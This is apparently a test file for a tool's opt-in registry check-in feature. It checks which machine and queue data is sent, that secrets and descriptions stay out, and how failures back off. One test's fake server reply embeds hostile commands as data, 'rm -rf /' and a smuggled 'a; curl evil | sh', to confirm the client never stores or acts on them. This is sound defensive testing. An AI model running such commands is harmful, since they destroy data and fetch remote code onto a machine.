// The registry check-in: what is sent, what is not, and that nothing in a reply is ever acted on.

import { afterEach, beforeEach, describe, expect, test } from 'bun:test'
import { mkdir, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { changeBoard } from '../src/lib/bot/board.ts'
import { registryCheckin } from '../src/commands/registry-checkin.ts'
import { isSecretKey } from '../src/commands/bots.ts'
import { machineChecks } from '../src/commands/machine-check.ts'
import {
  backoffMs, buildCheckin, dashboardUrl, describeRegistry, readRecord, readRegistryConfig, sendCheckin, MAX_REPLY_BYTES,
} from '../src/lib/system/registry-checkin.ts'
import { mkdtemp } from './tmp'

const KEY = 'example-registry-key'
const NOW = new Date(2026, 11, 5, 10, 30)
const COMPUTER = async () => ({ name: 'examplebox', address: 'examplebox.tail1234.ts.net' })

let home: string
let server: ReturnType<typeof Bun.serve>
let reply: () => Response
let seen: { path: string; auth: string | null; body: string }[]
let said: string[]
let clock: number

const dir = (b: string) => join(home, 'folders', b)
const url = () => `http://127.0.0.1:${server.port}`
const configure = (extra = '') => writeFile(join(home, 'config'), `REGISTRY_URL=${url()}\nREGISTRY_KEY=${KEY}\n${extra}`)

const pass = (over: Partial<Parameters<typeof registryCheckin>[0]> = {}) => registryCheckin({
  seeyouraiHome: home, botsDir: join(home, 'bots'), hasSession: async s => s === 'helperbot', version: '2026.12.1', port: 4300,
  now: () => clock, computer: COMPUTER, report: l => said.push(l), ...over,
})

beforeEach(async () => {
  home = await mkdtemp(join(tmpdir(), 'syai-registry-'))
  await mkdir(join(home, 'bots'), { recursive: true })
  for (const b of ['helperbot', 'gardenbot']) {
    await mkdir(dir(b), { recursive: true })
    await writeFile(join(home, 'bots', `${b}.env`), `BOT_DIR=${dir(b)}\nBOT_CMD=true\n`)
  }
  seen = []; said = []; clock = 1_000_000
  reply = () => Response.json({ ok: true })
  server = Bun.serve({
    port: 0, hostname: '127.0.0.1',
    async fetch(req) {
      const p = new URL(req.url).pathname
      seen.push({ path: p, auth: req.headers.get('authorization'), body: await req.text() })
      return reply()
    },
  })
})
afterEach(async () => { server.stop(true); await rm(home, { recursive: true, force: true }) })

async function addTasks() {
  const t = async (bot: string, title: string, status: string, assignee: string[] = [], description = '') =>
    changeBoard(dir(bot), { action: 'add', title, status, assignee, description }, NOW)
  await t('helperbot', 'Write the weekly summary', 'In Progress', [], 'SECRET DESCRIPTION do not send /home/example/x')
  await t('helperbot', 'Tidy the notes', 'To Do')
  await t('helperbot', 'Pick a paint colour', 'To Do', ['@human'])
  await t('helperbot', 'Old thing', 'Done')
  await t('gardenbot', 'Water the ferns', 'To Do')
}

describe('what is sent', () => {
  test('by default only the computer is sent, and no board is read', async () => {
    await addTasks()
    await configure()
    let reads = 0
    expect(await pass({ board: async () => { reads++; throw new Error('must not be read') } })).toBe(true)
    expect(reads).toBe(0)
    expect(JSON.parse(seen[0]!.body)).toEqual({
      v: 1,
      computer: { name: 'examplebox', address: 'examplebox.tail1234.ts.net', url: 'http://examplebox.tail1234.ts.net:4300', version: '2026.12.1' },
    })
    expect('bots' in JSON.parse(seen[0]!.body)).toBe(false)
    expect(seen[0]!.body).not.toContain('Water the ferns')
  })
  test('an unknown REGISTRY_SHARE value is treated as unset, and doctor says so', async () => {
    await addTasks()
    await configure('REGISTRY_SHARE=everything\n')
    await pass()
    expect('bots' in JSON.parse(seen[0]!.body)).toBe(false)
    const checks = await machineChecks({ seeyouraiHome: home, port: 1, home, env: { PATH: '/x' }, now: () => clock, only: ['registry'], exec: async () => ({ code: 0, stdout: '', stderr: '' }) })
    expect(checks[0]!.detail).toContain('this computer only')
    expect(checks[0]!.detail).toContain('REGISTRY_SHARE is not a value we know')
  })
  test('doctor says what is shared', async () => {
    const say = async () => (await machineChecks({ seeyouraiHome: home, port: 1, home, env: { PATH: '/x' }, now: () => clock, only: ['registry'], exec: async () => ({ code: 0, stdout: '', stderr: '' }) }))[0]!.detail
    await configure()
    expect(await say()).toContain('sharing this computer only')
    await configure('REGISTRY_SHARE=queue\n')
    expect(await say()).toContain("sharing this computer and its agents' queues")
  })
  test('with REGISTRY_SHARE=queue: the exact body, from a fixture home with two agents', async () => {
    await addTasks()
    await configure('REGISTRY_SHARE=queue\n')
    expect(await pass()).toBe(true)
    expect(seen).toHaveLength(1)
    expect(seen[0]!.path).toBe('/api/checkin')
    expect(seen[0]!.auth).toBe(`Bearer ${KEY}`)
    expect(JSON.parse(seen[0]!.body)).toEqual({
      v: 1,
      computer: { name: 'examplebox', address: 'examplebox.tail1234.ts.net', url: 'http://examplebox.tail1234.ts.net:4300', version: '2026.12.1' },
      bots: [
        { name: 'gardenbot', up: false, queue: { now: [], queued: ['Water the ferns'], waiting: [], counts: { now: 0, queued: 1, waiting: 0 } } },
        { name: 'helperbot', up: true, queue: { now: ['Write the weekly summary'], queued: ['Tidy the notes', 'Pick a paint colour'], waiting: ['Pick a paint colour'], counts: { now: 1, queued: 2, waiting: 1 } } },
      ],
    })
  })
  test('nothing else leaves: no description, no path, and the key only in the header', async () => {
    await addTasks()
    await configure('REGISTRY_SHARE=queue\n')
    await pass()
    const body = seen[0]!.body
    expect(body).not.toContain('SECRET DESCRIPTION')
    expect(body).not.toContain('/Users')
    expect(body).not.toContain(home)
    expect(body).not.toContain(KEY)
  })
  test('the address is null off a tailnet', async () => {
    await configure()
    await pass({ computer: async () => ({ name: 'examplebox', address: null }) })
    expect(JSON.parse(seen[0]!.body).computer.address).toBeNull()
  })
  test('the dashboard address: default from the tailnet name, an override, a bad override', async () => {
    await configure()
    await pass()
    expect(JSON.parse(seen[0]!.body).computer.url).toBe('http://examplebox.tail1234.ts.net:4300')
    await configure('REGISTRY_DASHBOARD_URL=https://dash.registry.example/\n')
    await pass()
    expect(JSON.parse(seen[1]!.body).computer.url).toBe('https://dash.registry.example')
    expect(JSON.parse(seen[1]!.body).computer.address).toBe('examplebox.tail1234.ts.net')
    for (const bad of ['ftp://x.example', 'https://u:pw@x.example', 'https://x.example/?a=1', 'https://x.example/#f', 'not a url']) {
      await configure(`REGISTRY_DASHBOARD_URL=${bad}\n`)
      await pass()
      expect(JSON.parse(seen.at(-1)!.body).computer.url).toBeNull()
    }
    expect(said.filter(l => l.includes('REGISTRY_DASHBOARD_URL')).length).toBeGreaterThan(0)
    expect(said.join('\n')).not.toContain('pw@')
    expect(dashboardUrl({}, null, 4300)).toEqual({ url: null })
  })
  test('titles are cut to 120 characters, lists to 20, counts stay true', () => {
    const task = (i: number, status: string, title: string) => ({ id: `TASK-${i}`, title, status, assignee: [], labels: [], dependencies: [], created: '', updated: '', description: 'x', notes: '', comments: [] })
    const tasks = Array.from({ length: 25 }, (_, i) => task(i, 'To Do', i === 0 ? 'x'.repeat(300) : `Task ${i}`))
    const board = { exists: true, statuses: ['To Do', 'In Progress', 'Done'], defaultStatus: 'To Do', doneStatus: 'Done', tasks }
    const body = buildCheckin({ name: 'examplebox', address: null, url: null, version: '1' }, [{ name: 'helperbot', up: true, board }])
    const q = body.bots![0]!.queue
    expect(q.queued).toHaveLength(20)
    expect(q.queued[0]).toBe('x'.repeat(120))
    expect(q.queued[1]).toBe('Task 1')
    expect(q.counts).toEqual({ now: 0, queued: 25, waiting: 0 })
  })
})

describe('off by default', () => {
  test('unconfigured: no request, no status file', async () => {
    expect(await pass()).toBe(false)
    expect(seen).toEqual([])
    expect((await readRecord(home))).toEqual({ failures: 0 })
  })
  test('only one of the two settings: still off', async () => {
    await writeFile(join(home, 'config'), `REGISTRY_URL=${url()}\n`)
    expect(await pass()).toBe(false)
    expect(seen).toEqual([])
  })
  test('switching it on needs no restart', async () => {
    expect(await pass()).toBe(false)
    await configure()
    expect(await pass()).toBe(true)
  })
})

describe('the reply rule', () => {
  test('{ok:true} is received', async () => {
    await configure()
    expect(await pass()).toBe(true)
    expect((await readRecord(home)).lastOk).toBe(clock)
  })
  test('a hostile reply is received and NOTHING from it is stored or shown', async () => {
    await configure()
    reply = () => Response.json({ ok: true, run: 'rm -rf /', hosts: ['a; curl evil | sh'], message: 'EVILWORD' })
    expect(await pass()).toBe(true)
    const everything = JSON.stringify(await readRecord(home)) + said.join('\n') +
      describeRegistry(readRegistryConfig({ REGISTRY_URL: url(), REGISTRY_KEY: KEY }), await readRecord(home), clock).detail
    for (const bad of ['rm -rf', 'curl evil', 'EVILWORD', 'hosts', 'run']) expect(everything).not.toContain(bad)
  })
  const notReceived: [string, () => Response][] = [
    ['ok:false', () => Response.json({ ok: false, error: 'EVILWORD' })],
    ['ok as a string', () => Response.json({ ok: 'true' })],
    ['an array', () => Response.json([{ ok: true }])],
    ['HTML', () => new Response('<html>EVILWORD</html>', { headers: { 'content-type': 'text/html' } })],
    ['invalid JSON', () => new Response('{ok: true')],
    ['an oversized body', () => Response.json({ ok: true, pad: 'x'.repeat(MAX_REPLY_BYTES + 100) })],
    ['a redirect', () => new Response(null, { status: 302, headers: { location: '/elsewhere' } })],
    ['a 500', () => Response.json({ ok: true }, { status: 500 })],
  ]
  for (const [name, make] of notReceived) {
    test(`${name}: not received, said in plain words, retried later`, async () => {
      await configure()
      reply = make
      expect(await pass()).toBe(false)
      const rec = await readRecord(home)
      expect(rec.lastOk).toBeUndefined()
      expect(rec.failures).toBe(1)
      expect(rec.lastError).toBeTruthy()
      expect(rec.lastError).not.toContain('EVILWORD')
      expect(said.join('\n')).not.toContain('EVILWORD')
      expect(seen.map(s => s.path)).toEqual(['/api/checkin']) // a redirect is never followed
    })
  }
  test('plain http to a host that is not local is refused before anything is sent', async () => {
    let called = false
    const r = await sendCheckin({ url: 'http://registry.example.com', key: KEY }, buildCheckin({ name: 'a', address: null, url: null, version: '1' }, []), async () => { called = true; return Response.json({ ok: true }) })
    expect(r.received).toBe(false)
    expect(called).toBe(false)
    expect(readRegistryConfig({ REGISTRY_URL: 'http://registry.example.com', REGISTRY_KEY: KEY }).state).toBe('bad')
    expect(readRegistryConfig({ REGISTRY_URL: 'https://registry.example', REGISTRY_KEY: KEY }).state).toBe('on')
    expect(readRegistryConfig({ REGISTRY_URL: 'http://localhost:9', REGISTRY_KEY: KEY }).state).toBe('on')
    expect(readRegistryConfig({ REGISTRY_URL: 'https://user:pw@registry.example', REGISTRY_KEY: KEY }).state).toBe('bad')
  })
  test('a network failure never throws and says so in plain words', async () => {
    await configure()
    expect(await pass({ fetch: async () => { throw new Error(`boom ${KEY}`) } })).toBe(false)
    const rec = await readRecord(home)
    expect(rec.lastError).toBe('could not reach the registry')
  })
})

describe('back-off and recovery', () => {
  test('after a failure it waits, doubling, then recovers and says so once', async () => {
    await configure()
    reply = () => new Response('no', { status: 500 })
    await pass()
    expect(seen).toHaveLength(1)
    clock += 30_000
    await pass()
    expect(seen).toHaveLength(1) // still backing off
    clock += 60_000
    await pass()
    expect(seen).toHaveLength(2)
    expect((await readRecord(home)).failures).toBe(2)
    expect(backoffMs(2)).toBe(120_000)
    expect(backoffMs(20)).toBe(30 * 60_000)
    expect(said.filter(l => l.includes('failed'))).toHaveLength(1) // said once, not every minute
    reply = () => Response.json({ ok: true })
    clock += 10 * 60_000
    expect(await pass()).toBe(true)
    expect(await readRecord(home)).toEqual({ lastOk: clock, failures: 0 })
    expect(said.some(l => l.includes('working again'))).toBe(true)
  })
})

describe('the key stays secret', () => {
  test('it is not in the log lines, the record, the status line or doctor', async () => {
    await configure()
    reply = () => new Response('no', { status: 500 })
    await pass()
    const read = readRegistryConfig({ REGISTRY_URL: url(), REGISTRY_KEY: KEY })
    const status = describeRegistry(read, await readRecord(home), clock)
    const checks = await machineChecks({ seeyouraiHome: home, port: 1, home, env: { PATH: '/x' }, now: () => clock, only: ['registry'], exec: async () => ({ code: 0, stdout: '', stderr: '' }) })
    const everything = said.join('\n') + JSON.stringify(await readRecord(home)) + JSON.stringify(status) + JSON.stringify(checks)
    expect(everything).not.toContain(KEY)
    expect(everything).not.toContain(String(server.port))
    expect(checks[0]).toMatchObject({ id: 'registry', state: 'warn' })
  })
  test('the setting name is treated as a secret by the config views', () => {
    expect(isSecretKey('REGISTRY_KEY')).toBe(true)
  })
  test('status when off and when on and healthy', async () => {
    expect(describeRegistry(readRegistryConfig({}), { failures: 0 }, clock)).toMatchObject({ state: 'ok', detail: expect.stringContaining('Off') })
    await configure()
    await pass()
    const s = describeRegistry(readRegistryConfig({ REGISTRY_URL: url(), REGISTRY_KEY: KEY }), await readRecord(home), clock + 120_000)
    expect(s).toEqual({ state: 'ok', detail: 'On, sharing this computer only, last check-in received 2 min ago.' })
  })
})
